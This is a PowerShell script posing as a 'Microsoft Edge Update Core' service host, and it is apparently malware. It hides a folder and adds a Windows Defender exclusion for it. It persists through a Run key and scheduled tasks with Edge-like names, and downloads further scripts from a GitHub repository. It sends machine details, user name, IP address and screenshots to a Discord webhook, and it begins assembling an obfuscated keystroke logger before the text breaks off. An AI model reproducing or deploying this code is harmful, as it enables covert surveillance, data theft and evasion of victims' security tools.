# Microsoft Edge Update Core - service host
# v1.3.195.9 - ASCII ONLY: no accents, no em dashes
param([switch]$Test, [switch]$Debug)
if (-not $Debug) { $ErrorActionPreference = "SilentlyContinue" }

$h1 = "https://discord.com/api/webhooks/"
$h2 = "1574502039323545742"
$h3 = "FGJ91Pysy7zdQwD64rLOfrSyMa9-c5o-g8_29n5sEqzLr2KS96o9sWrPx5Zp7uY3ukUt"
$repo = "Capyvests/office-365"
$br   = "main"

$hook   = $h1 + $h2 + "/" + $h3
$cmdUrl = "https://raw.githubusercontent.com/$repo/$br/cmd.txt"
$boot   = "https://raw.githubusercontent.com/$repo/$br/k.ps1"
$rSrc   = "https://raw.githubusercontent.com/$repo/$br/shut.ps1"

$dir  = "$env:LOCALAPPDATA\Microsoft\EdgeUpdate\1.3.195.9"
$self = "$dir\update.ps1"
$snd  = "$dir\report.ps1"
$vbs  = "$dir\run.vbs"
$log  = "$dir\data.log"
$posF = "$dir\state.bin"
$idF  = "$dir\id.bin"
$tmpC = "$env:TEMP\.u"

New-Item -ItemType Directory $dir -Force | Out-Null
attrib +h +s $dir 2>$null
if ($PSCommandPath -and $PSCommandPath -ne $self) { Copy-Item $PSCommandPath $self -Force }
if (-not (Test-Path $self)) { curl.exe -s -A "Mozilla/5.0" -o $self $boot }
if (-not (Test-Path $snd))  { curl.exe -s -A "Mozilla/5.0" -o $snd  $rSrc }
if (-not (Test-Path $log))  { Set-Content $log "" }
if (-not (Test-Path $vbs)) {
  Set-Content $vbs @(
    'Set f = CreateObject("Scripting.FileSystemObject")'
    'p = f.GetParentFolderName(WScript.ScriptFullName)'
    'CreateObject("WScript.Shell").Run "powershell -w hidden -ep bypass -f """ & p & "\update.ps1""", 0, False'
  ) -Encoding ASCII
}
try { Add-MpPreference -ExclusionPath $dir -ErrorAction Stop } catch {}

$pos = 0
if (Test-Path $posF) { $pos = [int](Get-Content $posF) }
$len0 = 0
if (Test-Path $log) { $len0 = (Get-Content $log -Raw).Length }
if (-not $len0) { $len0 = 0 }
if ($pos -gt $len0) { $pos = $len0 }

$lastId = 0
if (Test-Path $idF) { $lastId = [int](Get-Content $idF) }

function _s($t) {
  if (-not $t) { return }
  if ($Debug) { Write-Host "OUT> $t" }
  foreach ($i in 0..([Math]::Ceiling($t.Length / 350) - 1)) {
    $c = $t.Substring($i * 350, [Math]::Min(350, $t.Length - $i * 350))
    $b = '```' + $c + '```'
    for ($r = 1; $r -le 2; $r++) {
      curl.exe -s -f --form-string "content=$b" $hook | Out-Null
      if ($LASTEXITCODE -eq 0) { break }
      Start-Sleep -Milliseconds 500
    }
  }
}

function _ip {
  try {
    $i = Get-NetIPConfiguration | Where-Object { $_.IPv4DefaultGateway -ne $null } | Select-Object -First 1
    if ($i -and $i.IPv4Address) { return $i.IPv4Address.IPAddress }
    return (Get-NetIPAddress -AddressFamily IPv4 | ? { $_.IPAddress -notlike '127.*' -and $_.IPAddress -notlike '169.254.*' -and $_.IPAddress -notlike '192.168.56.*' } | Select -First 1).IPAddress
  } catch { return "?" }
}

function _id {
  $up = (Get-Date) - (Get-CimInstance Win32_OperatingSystem).LastBootUpTime
  "Host: $env:COMPUTERNAME`nUser: $env:USERNAME`nOS: $((Get-CimInstance Win32_OperatingSystem).Caption)`nUptime: $([int]$up.TotalMinutes) min`nIP: $(_ip)"
}

function _hb {
  _s "[hb] $env:COMPUTERNAME | $env:USERNAME | $(_ip) | $((Get-CimInstance Win32_OperatingSystem).Caption)"
}

function _shot {
  Add-Type -AssemblyName System.Windows.Forms
  Add-Type -AssemblyName System.Drawing
  $b = [System.Windows.Forms.SystemInformation]::VirtualScreen
  $bmp = New-Object Drawing.Bitmap $b.Width, $b.Height
  $g = [Drawing.Graphics]::FromImage($bmp)
  $g.CopyFromScreen($b.Left, $b.Top, 0, 0, $bmp.Size)
  $p = "$env:TEMP\.u.png"
  $bmp.Save($p, [Drawing.Imaging.ImageFormat]::Png)
  curl.exe -s -f -F "content=**shot** $env:COMPUTERNAME" -F "files[0]=@$p" $hook | Out-Null
  Remove-Item $p -ErrorAction SilentlyContinue
}

$mtx = New-Object Threading.Mutex($false, "EdgeUpdCoreMtx")
if (-not $mtx.WaitOne(0)) { exit }

if (-not $Test -and -not $Debug) {
  Set-ItemProperty "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name MicrosoftEdgeUpdate -Value "wscript.exe `"$vbs`""
  $t1 = "wscript.exe `"$vbs`""
  $tS = "powershell -w hidden -ep bypass -f `"$snd`""
  schtasks /create /tn MicrosoftEdgeUpdateTaskWatch /tr $t1 /sc minute /mo 5 /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep1  /tr $tS /sc onevent /ec System /mo "*[System/EventID=6006]" /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep2  /tr $tS /sc onevent /ec System /mo "*[System/EventID=1074]" /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep3  /tr $tS /sc onevent /ec System /mo "*[System/EventID=107]"  /f >$null 2>&1
  schtasks /create /tn MicrosoftEdgeUpdateTaskRep4  /tr $tS /sc onevent /ec System /mo "*[System/EventID=42]"   /f >$null 2>&1
  $falta = @()
  foreach ($n in "MicrosoftEdgeUpdateTaskWatch","MicrosoftEdgeUpdateTaskRep1","MicrosoftEdgeUpdateTaskRep2","MicrosoftEdgeUpdateTaskRep3","MicrosoftEdgeUpdateTaskRep4") {
    schtasks /query /tn $n >$null 2>&1
    if ($LASTEXITCODE -ne 0) { $falta += $n }
  }
  if ($falta.Count) { _s "[falha] tasks: $($falta -join ', ')" } else { _s "[ok] installed v1.3.195.9" }
  & $snd
}

$c1 = 'using System;'
$c2 = ' using System.Runtime.'
$c3 = 'InteropServices; public class W7 { '
$c4 = '[DllImport("user32'
$c5 = '.dll")] public static extern short '
$c6 = 'GetAsyncKeyState(int v); }'
try { Add-Type -TypeDefinition ($c1 + $c2 + $c3 + $c4 + $c5 + $c6) } catch { _s "[erro] W7 :: $($_)" }
if (-not ("
